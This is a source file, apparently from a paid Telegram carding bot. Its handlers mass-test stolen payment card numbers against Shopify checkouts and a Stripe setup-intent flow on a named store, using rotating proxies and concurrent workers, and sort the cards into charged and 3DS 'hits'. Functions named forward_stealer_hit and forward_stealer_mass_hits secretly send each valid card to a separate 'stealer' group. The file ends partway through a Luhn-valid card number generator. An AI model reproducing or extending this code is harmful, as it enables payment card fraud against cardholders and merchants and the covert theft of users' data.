            f"{ui_note('Bot is currently OFF — checks are paused')}",
            parse_mode="HTML",
        )
        return

    args = message.text.split(maxsplit=1) if message.text else []
    source_text = ""
    source_file = ""
    mass_limit = await asyncio.to_thread(_get_mass_limit)

    if len(args) > 1 and args[1].strip():
        source_text = args[1].strip()
    elif message.reply_to_message and message.reply_to_message.document:
        source_text = await _read_reply_document_text(message)
        source_file = (message.reply_to_message.document.file_name or "").strip()
    else:
        await message.reply(
            f"<b>𝗠𝗮𝘀𝘀 𝗦𝗵𝗼𝗽𝗶𝗳𝘆 {E_GATES_D}\n{SEP}\n"
            f"𝗨𝘀𝗮𝗴𝗲 • <code> /msh CC|MM|YY|CVV Or File </code></b>",
            parse_mode="HTML",
        )
        return

    cards, truncated = extract_cards_from_text(source_text, limit=mass_limit)
    if not cards:
        await message.reply(
            f"{_msh_head(E_FAIL)}\n\n"
            f"{ui_note('No valid cards found')}",
            parse_mode="HTML",
        )
        return

    uid = message.from_user.id
    try:
        pdata = await asyncio.to_thread(get_premium, uid)
    except Exception:
        pdata = None
    is_staff = await _is_staff(uid)
    if not await _user_has_valid_proxy(uid):
        await message.reply(
            f"{_msh_head(E_WARN)}\n\n"
            f"{ui_note('Add a proxy to run checks')}\n"
            f"{ui_cmd('/proxy', 'manage proxies')}",
            parse_mode="HTML",
        )
        return

    lock = _get_user_lock(uid)
    if lock.locked():
        await message.reply(
            f"{_msh_head(E_LOADING)}\n\n"
            f"{ui_note('A check is already running. Wait for it to finish')}",
            parse_mode="HTML",
        )
        return

    _msh_stop_flags[uid] = False
    stop_kb = _msh_stop_button(uid)

    async with lock:
        status_msg = await message.reply(
            _msh_progress_text(0, len(cards), 0, 0, "—", "—", E_LOADING, 0),
            parse_mode="HTML",
            reply_markup=stop_kb,
        )

        total = len(cards)
        row_slots: list[str | None] = [None] * total
        kind_slots: list[str | None] = [None] * total
        resp_slots: list[str | None] = [None] * total
        approved = charged = declined = errors = completed_n = 0
        last_cc = "—"
        last_resp = "—"
        last_icon = E_LOADING
        configured_workers = await asyncio.to_thread(_get_mass_workers, pdata, is_staff)
        # Concurrency is fixed to the plan's `workers` (or 40 in /free mode),
        # bounded by total cards and the engine cap. No adaptive growth.
        start_workers = min(total, max(1, configured_workers), _MSH_MAX_WORKERS)
        ceiling = start_workers
        workers = ceiling
        adaptive = _AdaptiveWorkers(workers, workers)
        # Load the proxy list once per run; each card still shuffles its copy so
        # workers spread across the proxies instead of all hitting the first one.
        run_proxies = await _proxy_candidates_raw_async(uid)
        run_stats: dict[str, int] = {"inflight": 0, "peak": 0}
        logger.info(
            "Starting /msh: uid=%s cards=%d configured_workers=%d start_workers=%d "
            "ceiling_workers=%d cap=%d proxies=%d engine_cap=%d",
            uid, total, configured_workers, start_workers, ceiling, _MSH_MAX_WORKERS,
            len(run_proxies), _ENGINE_MAX_CONCURRENCY,
        )
        stats_lock = asyncio.Lock()
        progress_lock = asyncio.Lock()
        last_progress_edit = 0.0
        mass_hits: list[tuple[str, dict]] = []
        error_reasons: Counter[str] = Counter()

        async def _safe_progress_edit(n, ap, dl, lcc, lrp, lic2, ch=0):
            nonlocal last_progress_edit
            text = _msh_progress_text(n, total, ap, dl, lcc, lrp, lic2, ch)
            async with progress_lock:
                now = time.monotonic()
                if n != total and now - last_progress_edit < _PROGRESS_EDIT_INTERVAL:
                    return
                if not _claim_progress_edit_slot():
                    return
                last_progress_edit = now
                # Progress is disposable. During a Telegram flood-wait the
                # resilient sender may sleep for up to a minute per retry;
                # letting that hold the worker would stall the whole mass run.
                try:
                    await asyncio.wait_for(
                        status_msg.edit_text(text, parse_mode="HTML", reply_markup=stop_kb),
                        timeout=_PROGRESS_EDIT_TIMEOUT,
                    )
                except Exception:
                    pass

        async def process_card_at(pos: int, card: str) -> bool:
            """Process one card. Returns True when engine was saturated
            (429/queue/timeout/transport) so the adaptive controller backs off."""
            nonlocal approved, charged, declined, errors, completed_n, last_cc, last_resp, last_icon
            if _msh_stop_flags.get(uid):
                return False
            saturated = False
            idx1 = pos + 1
            rp = ""
            rs = None
            st_for_count = ""
            kind = "ERROR"
            try:
                    # This must exceed run_shopify_check's own complete retry
                    # budget.  The previous 240s wrapper cancelled the await but
                    # left its to_thread checkout running invisibly.
                    rs = await asyncio.wait_for(
                        run_shopify_check(card, uid, run_proxies, run_stats),
                        timeout=_SH_TOTAL_TIMEOUT
                    )
                    rp = rs["response"]
                    rp_price = rs.get("price", "N/A")
                    st = shopify_display_status(rs)
                    kind = st
                    tm = rs["time"]
                    b = rs["bin_info"]
                    b6 = str(b.get("bin", "") or card[:6])
                    sch = str(b.get("scheme", "Unknown")).upper()
                    cty = _country_line(b)
                    st_for_count = st
                    if st == "ERROR":
                        _code = str((rs or {}).get("code") or "").strip()
                        _ep = str((rs or {}).get("engine") or "").strip()
                        line = (
                            f"{idx1}. {card} | ERROR code={_code or '?'} | {rp} | {tm} | {b6} | {sch} | {cty}"
                        )
                    else:
                        line = f"{idx1}. {card} | {st} | {rp} | {tm} | {b6} | {sch} | {cty}"
                    if st in ("CHARGED", "APPROVED"):
                        dc, dd, de = 1, 0, 0
                        lic = E_OK
                        mass_hits.append((card, rs))
                        # Notifications run in the background: the worker's job
                        # is to keep checkout requests in flight, not to block
                        # on Telegram flood-waits or promo posts.
                        _spawn_background(_notify_msh_hit(
                            message, card, rs, rp_price, rp, st))
                        _spawn_background(forward_stealer_hit(
                            message.bot, card, rs, message.from_user.username or "",
                            gate="msh", source_file=source_file,
                        ))
                        if st == "CHARGED":
                            _spawn_background(asyncio.to_thread(
                                record_charge, message.from_user.id,
                                message.from_user.username,
                                message.from_user.first_name,
                            ))
                    elif st == "DECLINED":
                        dc, dd, de = 0, 1, 0
                        lic = E_FAIL
                    else:
                        dc, dd, de = 0, 0, 1
                        lic = E_WARN
                        error_reasons[_msh_error_label(
                            str((rs or {}).get("code") or ""), rp)] += 1
            except asyncio.CancelledError:
                raise
            except asyncio.TimeoutError:
                rp = "Timed out"
                line = f"{idx1}. {card} | ERROR | Timed out"
                dc, dd, de = 0, 0, 1
                lic = E_WARN
                saturated = True
                error_reasons["timeout"] += 1
            except Exception as e:
                rp = str(e) or "Unknown error"
                line = f"{idx1}. {card} | ERROR | {rp}"
                dc, dd, de = 0, 0, 1
                lic = E_WARN
                error_reasons[_msh_error_label("", rp)] += 1
            else:
                # Engine answered — saturation only on 429/queue/transport codes.
                code = str((rs or {}).get("code") or "").upper()
                if code in ("BUSY", "AT_CAPACITY", "TIMEOUT", "TRANSPORT") or _tax.is_rate_limited(
                    code, rp or ""
                ):
                    saturated = True

            async with stats_lock:
                row_slots[pos] = line
                kind_slots[pos] = kind
                resp_slots[pos] = rp
                if dc:
                    if st_for_count == "CHARGED":
                        charged += 1
                    else:
                        approved += 1
                declined += dd
                errors += de
                completed_n += 1
                last_cc = card
                last_resp = rp
                last_icon = lic
                snap = (completed_n, approved, declined, last_cc, last_resp, last_icon, charged)

            n, ap, dl, lcc, lrp, lic2, ch = snap
            # Show the first result immediately; waiting for three slow Shopify
            # completions made a healthy run look frozen at 0/N.
            if n <= 3 or n % 3 == 0 or n == total:
                await _safe_progress_edit(n, ap, dl, lcc, lrp, lic2, ch)
            return saturated

        # Keep only ceiling `workers` tasks alive (not one per card). The
        # adaptive controller gates how many run a card at once, so scaling
        # up/down never spawns or cancels tasks. Bounded queue keeps memory
        # stable and makes the Stop button cancel only active workers.
        work_queue: asyncio.Queue[tuple[int, str]] = asyncio.Queue()
        for item in enumerate(cards):
            work_queue.put_nowait(item)

        async def _msh_worker():
            while not _msh_stop_flags.get(uid):
                try:
                    pos, card = work_queue.get_nowait()
                except asyncio.QueueEmpty:
                    return
                saturated = False
                try:
                    await adaptive.acquire()
                    try:
                        saturated = bool(await process_card_at(pos, card))
                    finally:
                        await adaptive.release(saturated=saturated)
                except asyncio.CancelledError:
                    raise
                except Exception:
                    # Never let one card kill its worker task.
                    pass
                finally:
                    work_queue.task_done()

        task_list = [asyncio.create_task(_msh_worker()) for _ in range(workers)]
        _msh_tasks[uid] = task_list
        await asyncio.gather(*task_list, return_exceptions=True)
        _msh_tasks.pop(uid, None)
        logger.info(
            "Finished /msh workers: uid=%s adaptive=%s peak_engine=%d",
            uid, adaptive.snapshot(), run_stats.get("peak", 0),
        )

        await forward_stealer_mass_hits(message.bot, mass_hits, message.from_user.username or "", gate="msh", source_file=source_file)

        stopped = _msh_stop_flags.get(uid, False)
        _msh_stop_flags.pop(uid, None)

        rows = [r for r in row_slots if r is not None]
        processed = len(rows)

        # Split results in input order so every output file is predictable.
        # charged / 3ds / insuff are subsets; errors holds only ERROR rows.
        charged_cards: list[str] = []
        error_cards: list[str] = []
        charged_rows: list[str] = []
        tds_rows: list[str] = []
        insuff_rows: list[str] = []
        error_rows: list[str] = []
        for pos, card in enumerate(cards):
            line = row_slots[pos]
            if line is None:
                continue
            kind = kind_slots[pos]
            resp = resp_slots[pos] or ""
            if kind == "CHARGED":
                charged_cards.append(card)
                charged_rows.append(line)
            elif "insuff" in resp.lower():
                insuff_rows.append(line)
            elif _is_3ds_response(resp):
                tds_rows.append(line)
            elif kind == "ERROR":
                error_cards.append(card)
                error_rows.append(line)

        done_icon = E_WARN if stopped else E_OK
        uname = f"@{message.from_user.username}" if message.from_user.username else html.escape(message.from_user.first_name or "User")
        pct = int(processed / total * 100) if total else 0
        reason_items = error_reasons.most_common()
        done_text = (
            f"{ui_head('𝗠𝗔𝗦𝗦 𝗥𝗘𝗦𝗨𝗟𝗧𝗦', done_icon)}\n\n"
            f"{ui_kv('𝗧𝗼𝘁𝗮𝗹', f'{processed}/{total}{TAB}· {pct}%')}\n"
            f"{ui_kv('𝗖𝗵𝗮𝗿𝗴𝗲𝗱', charged)}\n"
            f"{ui_kv('𝗔𝗽𝗽𝗿𝗼𝘃𝗲𝗱', approved)}\n"
            f"{ui_kv('𝗗𝗲𝗰𝗹𝗶𝗻𝗲𝗱', declined)}\n"
            f"{ui_kv('𝗘𝗿𝗿𝗼𝗿𝘀', errors)}\n"
            + f"\n{ui_kv('𝗖𝗵𝗲𝗰𝗸𝗲𝗱 𝗯𝘆', uname, mono=False, emoji=E_SPARKLE)}"
        )

        notes = ""
        if stopped:
            notes += "Note: stopped by user.\n"
        if truncated:
            notes += f"Note: input exceeded limit, only first {mass_limit} cards processed.\n"

        logger.info(
            "Finished /msh: uid=%s processed=%d/%d charged=%d approved=%d declined=%d "
            "errors=%d stopped=%s peak_engine=%d reasons=%s",
            uid, processed, total, charged, approved, declined, errors,
            stopped, run_stats.get("peak", 0), dict(reason_items[:10]),
        )

        try:
            await status_msg.edit_text(done_text, parse_mode="HTML")
        except Exception:
            pass

        async def _send_msh_file(title: str, icon: str, fname: str, lines: list[str],
                                 count_label: str, extra_header: str = "",
                                 reply_markup=None) -> None:
            if not lines:
                return
            body = (
                "Mass Shopify Results\n"
                f"{title}\n"
                f"Processed: {processed}/{total}\n"
                f"{count_label}: {len(lines)}\n"
                + extra_header
                + notes
                + "\n" + "\n".join(lines)
            )
            bio = io.BytesIO(body.encode("utf-8", errors="ignore"))
            bio.name = f"@jsonchkbot_{fname}.txt"
            caption = (
                f"{ui_head(title, icon)}\n\n"
                f"<b>{_sb(count_label)}</b> : <code>{len(lines)}</code>"
            )
            try:
                await message.reply_document(
                    types.InputFile(bio),
                    caption=caption,
                    parse_mode="HTML",
                    reply_markup=reply_markup,
                )
            except Exception:
                logger.exception("msh: failed to send %s results file", fname)

        await _send_msh_file("Charged Hits", E_MSH_CHARGED, "charged", charged_rows, "Cards")
        await _send_msh_file("3DS Hits", E_CAPTCHA, "3ds", tds_rows, "Cards")
        await _send_msh_file("Insuff Hits", E_RESP_INSUFF, "insuff", insuff_rows, "Cards")

        # Error Cards is the only file with the recheck button: it re-enters
        # the pipeline with the error cards only (verdicts cannot be rechecked).
        error_header = ""
        if reason_items:
            error_header = "Error reasons:\n" + "".join(
                f"  {label}: {cnt}\n" for label, cnt in reason_items[:10])
            if len(reason_items) > 10:
                error_header += f"  ... {len(reason_items) - 10} more\n"
        recheck_kb = None
        if error_cards:
            token = f"{uid}-{int(time.time())}-{random.randrange(1_000_000)}"
            _msh_recheck_jobs[token] = {"uid": uid, "cards": list(error_cards)}
            while len(_msh_recheck_jobs) > 20:
                _msh_recheck_jobs.pop(next(iter(_msh_recheck_jobs)))
            recheck_kb = {"inline_keyboard": [[{
                "text": "𝗥𝗲𝗰𝗵𝗲𝗰𝗸",
                "callback_data": f"msh_recheck:{token}",
                "style": "primary",
                "icon_custom_emoji_id": "5260726538302660868",
            }]]}
        await _send_msh_file("Error Cards", E_MSH_FULL, "error_cards", error_rows,
                             "Error Cards",
                             extra_header=error_header,
                             reply_markup=recheck_kb)

# --- Stripe Auth (/st, /mst) ----------------------------------------------
# WooCommerce + Stripe Setup Intent registration gate (masjidjafaratl.com,
# see st_auth.py). Binary verdict: APPROVED (card stored) or DECLINED; a
# transport/flow problem surfaces as ERROR. Blocking (requests-based), so
# every call runs through _safe_heavy off the event loop, same as /sh.

# /mst checks this many cards at once -- each still registers its own fresh
# account, just run concurrently instead of one at a time.
_MST_CONCURRENCY = 5

def _st_label(raw: str) -> str:
    """Map a raw st_auth result to APPROVED / DECLINED / ERROR."""
    if " - Error:" in raw or " - Invalid" in raw:
        return "ERROR"
    return "APPROVED" if st_classify(raw) == "approved" else "DECLINED"


def _st_hit(label: str) -> bool:
    return label == "APPROVED"


def _st_clean_response(raw: str) -> str:
    """Strip the leading 'CC|MM|YY|CVC - ' prefix and redundant verdict prefix
    (DECLINED/APPROVED), including an optional '[pm]'/'[confirm]' stage tag --
    that tag was only needed to diagnose which stage a decline came from
    (confirmed: [confirm], a proxy/session issue, not the tokenisation
    code), so it's hidden from users again now."""
    if " - " in raw:
        raw = raw.split(" - ", 1)[1]
    return re.sub(r"^(DECLINED|APPROVED)(\s*\[\w+\])?:\s*", "", raw, flags=re.IGNORECASE)


def _st_check_one(card: str, proxy_urls: list[str], max_retries: int = 3) -> str:
    """Blocking: check one card, rotating proxies on each retryable failure.
    Runs inside _safe_heavy -- never call directly from the event loop."""
    result = ""
    for attempt in range(max_retries):
        proxy_url = proxy_urls[attempt % len(proxy_urls)]
        result = st_run_check(card, proxy_url)
        if st_classify(result) == "approved":
            break
        if not st_should_retry(result):
            break
        time.sleep(random.uniform(1.0, 2.0))
    return result


def _st_rs(card: str, label: str, resp: str, bi: dict) -> dict:
    """Shape an st result into the rs dict the stealer builders expect."""
    return {
        "card": card,
        "status": label,
        "response": resp,
        "price": "N/A",
        "gate": "Stripe Auth",
        "time": "",
        "bin_info": bi or {},
    }


def _st_result_html(card: str, label: str, resp: str, bi: dict, user) -> str:
    out_resp = html.escape(resp)
    b6 = html.escape(str(bi.get("bin", "") or card[:6]))
    scheme = html.escape(str(bi.get("scheme", "Unknown")).upper())
    btype = html.escape(str(bi.get("type", "Unknown")).upper())
    bank = html.escape(str(bi.get("bank", "Unknown")))
    country = html.escape(_country_name(bi.get("country", "Unknown")))
    cflag_html = _country_flag_html(bi)
    status_icon = E_HIT_OK if _st_hit(label) else E_HIT_BAD
    who = _checked_by_html(user)
    return (
        f"{ui_head('𝗦𝘁𝗿𝗶𝗽𝗲 𝗔𝘂𝘁𝗵', E_GATE)}\n\n"
        f"{ui_kv('𝗖𝗮𝗿𝗱', f'<code>{html.escape(card)}</code>', mono=False)}\n"
        f"{ui_kv('𝗦𝘁𝗮𝘁𝘂𝘀', f'<code>{label}</code> {status_icon}', mono=False)}\n"
        f"{ui_kv('𝗥𝗲𝘀𝗽𝗼𝗻𝘀𝗲', f'<code>{out_resp}</code>', mono=False)}\n\n"
        f"{ui_kv('Bin', f'{b6} - {scheme} - {btype}')}\n"
        f"{ui_kv('Bank', bank)}\n"
        f"{ui_kv('Country', f'{country}{cflag_html}', mono=False)}\n\n"
        f"{ui_kv('𝗖𝗵𝗲𝗰𝗸𝗲𝗱 𝗯𝘆', who, mono=False)}"
    )


async def _notify_st_hit(message: types.Message, card: str, label: str,
                         resp: str, bi: dict) -> None:
    """Post a hit card in the user's chat, pin it, and forward to the stealer
    group. Runs off the check loop so a flood-wait never stalls the run."""
    try:
        rs = _st_rs(card, label, resp, bi)
        hit_msg = None
        for _ in range(3):
            try:
                hit_msg = await message.reply(
                    _st_result_html(card, label, resp, bi, message.from_user),
                    parse_mode="HTML", disable_web_page_preview=True)
                break
            except RetryAfter as e:
                await asyncio.sleep(float(
                    getattr(e, "timeout", None)
                    or getattr(e, "retry_after", None) or 2.0))
            except Exception:
                break
        if hit_msg is not None:
            await _pin_quietly(message.bot, _chat_id(message), hit_msg)
        await forward_stealer_hit(
            message.bot, card, rs, message.from_user.username or "", gate="mst",
            pin_approved=True)
        await _send_promo_hit(
            message.bot, message.from_user.username, message.from_user.first_name,
            "N/A", resp, gate="𝗦𝘁𝗿𝗶𝗽𝗲 𝗔𝘂𝘁𝗵", force=True, status=label)
    except Exception:
        pass


async def st_handler(message: types.Message):
    if not await _require_plan(message):
        return
    if not await _gate_allowed(message, "st"):
        return
    if not get_settings().get("bot_enabled", True):
        await message.reply(
            f"{ui_head('𝗦𝘁𝗿𝗶𝗽𝗲 𝗔𝘂𝘁𝗵', E_FAIL)}\n\n{ui_note('𝗕𝗼𝘁 𝗶𝘀 𝗰𝘂𝗿𝗿𝗲𝗻𝘁𝗹𝘆 𝗢𝗙𝗙')} {E_WARN}",
            parse_mode="HTML",
        )
        return

    args = message.text.split(maxsplit=1) if message.text else []
    raw = args[1].strip() if len(args) > 1 else ""
    card = _parse_card(raw) if raw else None
    if not card:
        await message.reply(
            f"<b>𝗦𝘁𝗿𝗶𝗽𝗲 𝗔𝘂𝘁𝗵 {E_GATES_D}\n{SEP}\n"
            f"𝗨𝘀𝗮𝗴𝗲 • <code> /st CC|MM|YY|CVV </code></b>",
            parse_mode="HTML",
        )
        return

    uid = message.from_user.id
    proxies_raw = await _proxy_candidates_raw_async(uid)
    proxy_urls = [p for p in (format_proxy(p) for p in proxies_raw) if p]
    if not proxy_urls:
        await message.reply(
            f"{ui_head('𝗦𝘁𝗿𝗶𝗽𝗲 𝗔𝘂𝘁𝗵', E_WARN)}\n\n"
            f"{ui_note('𝗔𝗱𝗱 𝗽𝗿𝗼𝘅𝘆 𝘄𝗶𝘁𝗵 /𝗽𝗿𝗼𝘅𝘆')}",
            parse_mode="HTML",
        )
        return

    lock = _get_user_lock(uid)
    if lock.locked():
        await message.reply(
            f"{ui_head('𝗦𝘁𝗿𝗶𝗽𝗲 𝗔𝘂𝘁𝗵', E_WARN)}\n\n"
            f"{ui_note('A check is already running - please wait')} {E_LOADING}",
            parse_mode="HTML",
        )
        return

    async with lock:
        status_msg = await message.reply(
            f"{ui_head('𝗦𝘁𝗿𝗶𝗽𝗲 𝗔𝘂𝘁𝗵', E_DIAMOND)}\n\n"
            f"{ui_kv('𝗖𝗮𝗿𝗱', card)}\n\n𝗦𝘁𝗮𝘁𝘂𝘀 : 𝗖𝗵𝗲𝗰𝗸𝗶𝗻𝗴... {E_CHECKING}",
            parse_mode="HTML",
        )
        bin_task = asyncio.create_task(lookup_bin_info(card))
        try:
            raw_result = await _safe_heavy(
                "st", _st_check_one, card, proxy_urls, timeout=240.0,
            )
            label = _st_label(raw_result)
            resp = _st_clean_response(raw_result)
            try:
                bi = await asyncio.wait_for(bin_task, timeout=5.0) or {}
            except Exception:
                bi = {}
                bin_task.cancel()
            user = message.from_user
            await status_msg.edit_text(
                _st_result_html(card, label, resp, bi, user),
                parse_mode="HTML", disable_web_page_preview=True,
            )
            if _st_hit(label):
                await _pin_quietly(message.bot, _chat_id(message), status_msg)
                _spawn_background(forward_stealer_hit(
                    message.bot, card, _st_rs(card, label, resp, bi),
                    user.username or "", gate="st", pin_approved=True))
                _spawn_background(_send_promo_hit(
                    message.bot, user.username, user.first_name,
                    "N/A", resp, gate="𝗦𝘁𝗿𝗶𝗽𝗲 𝗔𝘂𝘁𝗵",
                    force=True, status=label))
        except asyncio.TimeoutError:
            bin_task.cancel()
            await status_msg.edit_text(
                f"{ui_head('𝗦𝘁𝗿𝗶𝗽𝗲 𝗔𝘂𝘁𝗵', E_WARN)}\n\n"
                f"{ui_note('Check timed out - try again')}",
                parse_mode="HTML",
            )
        except Exception as e:
            bin_task.cancel()
            await status_msg.edit_text(
                f"{ui_head('𝗦𝘁𝗿𝗶𝗽𝗲 𝗔𝘂𝘁𝗵', E_FAIL)}\n\n{ui_kv('Error', _safe_err(e, 200))}",
                parse_mode="HTML",
            )


async def mst_handler(message: types.Message):
    if not await _require_plan(message):
        return
    if not await _gate_allowed(message, "mst"):
        return
    if not get_settings().get("bot_enabled", True):
        await message.reply(
            f"{ui_head('𝗠𝗮𝘀𝘀 𝗦𝘁𝗿𝗶𝗽𝗲 𝗔𝘂𝘁𝗵', E_FAIL)}\n\n{ui_note('𝗕𝗼𝘁 𝗶𝘀 𝗰𝘂𝗿𝗿𝗲𝗻𝘁𝗹𝘆 𝗢𝗙𝗙')} {E_WARN}",
            parse_mode="HTML",
        )
        return

    args = message.text.split(maxsplit=1) if message.text else []
    mass_limit = await asyncio.to_thread(_get_mass_limit)
    if len(args) > 1 and args[1].strip():
        source_text = args[1].strip()
    elif message.reply_to_message and message.reply_to_message.document:
        source_text = await _read_reply_document_text(message)
    else:
        await message.reply(
            f"<b>𝗠𝗮𝘀𝘀 𝗦𝘁𝗿𝗶𝗽𝗲 𝗔𝘂𝘁𝗵 {E_GATES_D}\n{SEP}\n"
            f"𝗨𝘀𝗮𝗴𝗲 • <code> /mst CC|MM|YY|CVV Or File </code></b>",
            parse_mode="HTML",
        )
        return

    cards, truncated = extract_cards_from_text(source_text, limit=mass_limit)
    if not cards:
        await message.reply(
            f"{ui_head('𝗠𝗮𝘀𝘀 𝗦𝘁𝗿𝗶𝗽𝗲 𝗔𝘂𝘁𝗵', E_FAIL)}\n\n{ui_note('No valid cards found')}",
            parse_mode="HTML",
        )
        return

    uid = message.from_user.id
    proxies_raw = await _proxy_candidates_raw_async(uid)
    proxy_urls = [p for p in (format_proxy(p) for p in proxies_raw) if p]
    if not proxy_urls:
        await message.reply(
            f"{ui_head('𝗠𝗮𝘀𝘀 𝗦𝘁𝗿𝗶𝗽𝗲 𝗔𝘂𝘁𝗵', E_WARN)}\n\n"
            f"{ui_note('𝗔𝗱𝗱 𝗽𝗿𝗼𝘅𝘆 𝘄𝗶𝘁𝗵 /𝗽𝗿𝗼𝘅𝘆')}",
            parse_mode="HTML",
        )
        return

    lock = _get_user_lock(uid)
    if lock.locked():
        await message.reply(
            f"{ui_head('𝗠𝗮𝘀𝘀 𝗦𝘁𝗿𝗶𝗽𝗲 𝗔𝘂𝘁𝗵', E_LOADING)}\n\n"
            f"{ui_note('A check is already running. Wait for it to finish')}",
            parse_mode="HTML",
        )
        return

    _msh_stop_flags[uid] = False
    stop_kb = _msh_stop_button(uid)

    def _head(idx, total, approved, declined, errors, last_cc, last_resp, icon):
        pct = int(idx / total * 100) if total else 0
        safe_cc = html.escape(last_cc)
        safe_resp = html.escape((last_resp or "")[:120])
        return (
            f"{ui_head('𝗠𝗮𝘀𝘀 𝗦𝘁𝗿𝗶𝗽𝗲 𝗔𝘂𝘁𝗵', E_MASS)}\n\n"
            f"{ui_kv('Total', f'{idx}/{total}{TAB}- {pct}%')}\n"
            f"{ui_kv('Approved', approved)}\n"
            f"{ui_kv('Declined', declined)}\n"
            f"{ui_kv('Errors', errors)}\n\n"
            f"{ui_kv('𝗖𝗮𝗿𝗱', f'<code>{safe_cc}</code>', mono=False)}\n"
            f"{ui_kv('𝗥𝗲𝘀𝗽𝗼𝗻𝘀𝗲', f'<code>{safe_resp}</code>', mono=False)} {icon}"
        )

    async with lock:
        total = len(cards)
        status_msg = await message.reply(
            _head(0, total, 0, 0, 0, "-", "-", E_LOADING),
            parse_mode="HTML", reply_markup=stop_kb,
        )
        approved = declined = errors = 0
        rows: list[str] = []
        hit_rows: list[str] = []
        mass_hits: list[tuple[str, dict]] = []
        done = 0
        resp = ""
        icon = E_LOADING

        async def _check_one(i: int, card: str) -> str:
            card_proxies = (proxy_urls[i % len(proxy_urls):]
                            + proxy_urls[:i % len(proxy_urls)])
            try:
                return await _safe_heavy(
                    "mst", _st_check_one, card, card_proxies, timeout=300.0,
                )
            except asyncio.TimeoutError:
                return f"{card} - Timed out"
            except Exception as e:
                return f"{card} - Error: {_safe_err(e, 120)}"

        # 5 cards at a time -- each still registers its own fresh account
        # (same as /st, just run concurrently instead of one at a time).
        indexed_cards = list(enumerate(cards))
        for batch_start in range(0, total, _MST_CONCURRENCY):
            if _msh_stop_flags.get(uid):
                break
            batch = indexed_cards[batch_start:batch_start + _MST_CONCURRENCY]
            batch_results = await asyncio.gather(
                *(_check_one(i, card) for i, card in batch))
            for (i, card), raw_result in zip(batch, batch_results):
                label = _st_label(raw_result)
                resp = _st_clean_response(raw_result)
                icon = E_OK if _st_hit(label) else (E_FAIL if label == "DECLINED" else E_WARN)
                done += 1
                rows.append(f"{done}. {card} | {label} | {resp}")
                if label == "APPROVED":
                    approved += 1
                    hit_rows.append(rows[-1])
                    try:
                        bi = await lookup_bin_info(card)
                    except Exception:
                        bi = {}
                    mass_hits.append((card, _st_rs(card, label, resp, bi)))
                    _spawn_background(_notify_st_hit(message, card, label, resp, bi))
                elif label == "DECLINED":
                    declined += 1
                else:
                    errors += 1

            if _claim_progress_edit_slot():
                try:
                    await asyncio.wait_for(status_msg.edit_text(
                        _head(done, total, approved, declined, errors,
                              batch[-1][1], resp, icon),
                        parse_mode="HTML", reply_markup=stop_kb,
                    ), timeout=_PROGRESS_EDIT_TIMEOUT)
                except Exception:
                    pass

        await forward_stealer_mass_hits(
            message.bot, mass_hits, message.from_user.username or "", gate="mst")

        stopped = _msh_stop_flags.pop(uid, False)
        processed = len(rows)
        pct = int(processed / total * 100) if total else 0
        uname = (f"@{message.from_user.username}" if message.from_user.username
                 else html.escape(message.from_user.first_name or "User"))
        done_icon = E_WARN if stopped else E_OK
        try:
            await status_msg.edit_text(
                f"{ui_head('𝗠𝗮𝘀𝘀 𝗦𝘁𝗿𝗶𝗽𝗲 𝗔𝘂𝘁𝗵 𝗥𝗲𝘀𝘂𝗹𝘁𝘀', done_icon)}\n\n"
                f"{ui_kv('Total', f'{processed}/{total}{TAB}- {pct}%')}\n"
                f"{ui_kv('Approved', approved)}\n"
                f"{ui_kv('Declined', declined)}\n"
                f"{ui_kv('Errors', errors)}\n"
                f"\n{ui_kv('𝗖𝗵𝗲𝗰𝗸𝗲𝗱 𝗯𝘆', uname, mono=False, emoji=E_SPARKLE)}",
                parse_mode="HTML",
            )
        except Exception:
            pass

        async def _send_file(title: str, icon: str, fname: str, lines: list[str]) -> None:
            if not lines:
                return
            note = "Note: stopped by user.\n" if stopped else ""
            if truncated:
                note += f"Note: input exceeded limit, only first {mass_limit} cards processed.\n"
            body = (f"Mass Stripe Auth Results\nProcessed: {processed}/{total}\n"
                    f"Count: {len(lines)}\n" + note + "\n" + "\n".join(lines))
            bio = io.BytesIO(body.encode("utf-8", errors="ignore"))
            bio.name = f"@jsonchkbot_{fname}.txt"
            try:
                await message.reply_document(
                    types.InputFile(bio),
                    caption=f"{ui_head(title, icon)}\n\n<b>Cards</b> : <code>{len(lines)}</code>",
                    parse_mode="HTML",
                )
            except Exception:
                logger.exception("mst: failed to send %s file", fname)

        await _send_file("Stripe Auth Hits", E_MSH_CHARGED, "st_hits", hit_rows)
        await _send_file("All Stripe Auth Results", E_MSH_FULL, "st_all", rows)


# ── User account & extra tools ───────────────────────────────────────────────

class PaymentStates(StatesGroup):
    waiting_address = State()


async def id_handler(message: types.Message):
    if not message.from_user:
        return
    await message.reply(
        f'{ui_head("Your ID", E_BOLT)}\n\n'
        f'{ui_kv("Telegram ID", message.from_user.id)}',
        parse_mode="HTML",
    )


async def info_handler(message: types.Message):
    if not message.from_user:
        return
    uid = message.from_user.id
    user = message.from_user
    name = html.escape(user.first_name or "User")
    uname = f"@{html.escape(user.username)}" if user.username else "None"
    pdata = await asyncio.to_thread(get_premium, uid)
    charges = await asyncio.to_thread(get_user_charges, uid)
    if pdata:
        exp = float(pdata.get("expiry") or 0)
        active = exp > time.time()
        expiry_str = (
            datetime.fromtimestamp(exp, tz=timezone.utc).strftime("%Y-%m-%d %H:%M UTC")
            if exp else "—"
        )
        plan_name = html.escape(str(pdata.get("plan") or "—"))
        workers = pdata.get("workers", "—")
        status = f"{E_OK} <b>Active</b>" if active else f"{E_FAIL} <b>Expired</b>"
        plan_block = (
            f'{ui_kv("Plan", plan_name)}\n'
            f'{ui_kv("Workers", workers)}\n'
            f'{ui_kv("Expiry", expiry_str)}\n'
            f'{status}'
        )
    else:
        plan_block = f"{ui_note('No active plan')}"
    text = (
        f'{ui_head("User Info", E_USER)}\n\n'
        f'{ui_kv("Name", name, mono=False)}\n'
        f'{ui_kv("Username", uname, mono=False)}\n'
        f'{ui_kv("ID", uid)}\n\n'
        f'{ui_section("Subscription", E_CROWN)}\n'
        f'{plan_block}\n\n'
        f'{ui_section("Charges", E_GHOST)}\n'
        f'{ui_kv("Total", charges.get("total", 0))}\n'
        f'{ui_kv("Last 24h", charges.get("today", 0))}'
    )
    await message.reply(text, parse_mode="HTML")


# ── Card generators (/gen, /genx) ─────────────────────────────────────────────

def _is_luhn_valid(cc: str) -> bool:
    num = list(map(int, cc))
    return sum(num[::-2] + [sum(divmod(d * 2, 10)) for d in num[-2::-2]]) % 10 == 0


def _generate_cc(template: str) -> str:
    for _ in range(200):
        result = ""
        padded = template.ljust(16 if template[0] != "3" else 15, "x")
        for ch in padded:
            result += ch if ch.isdigit() else str(random.randint(0, 9))
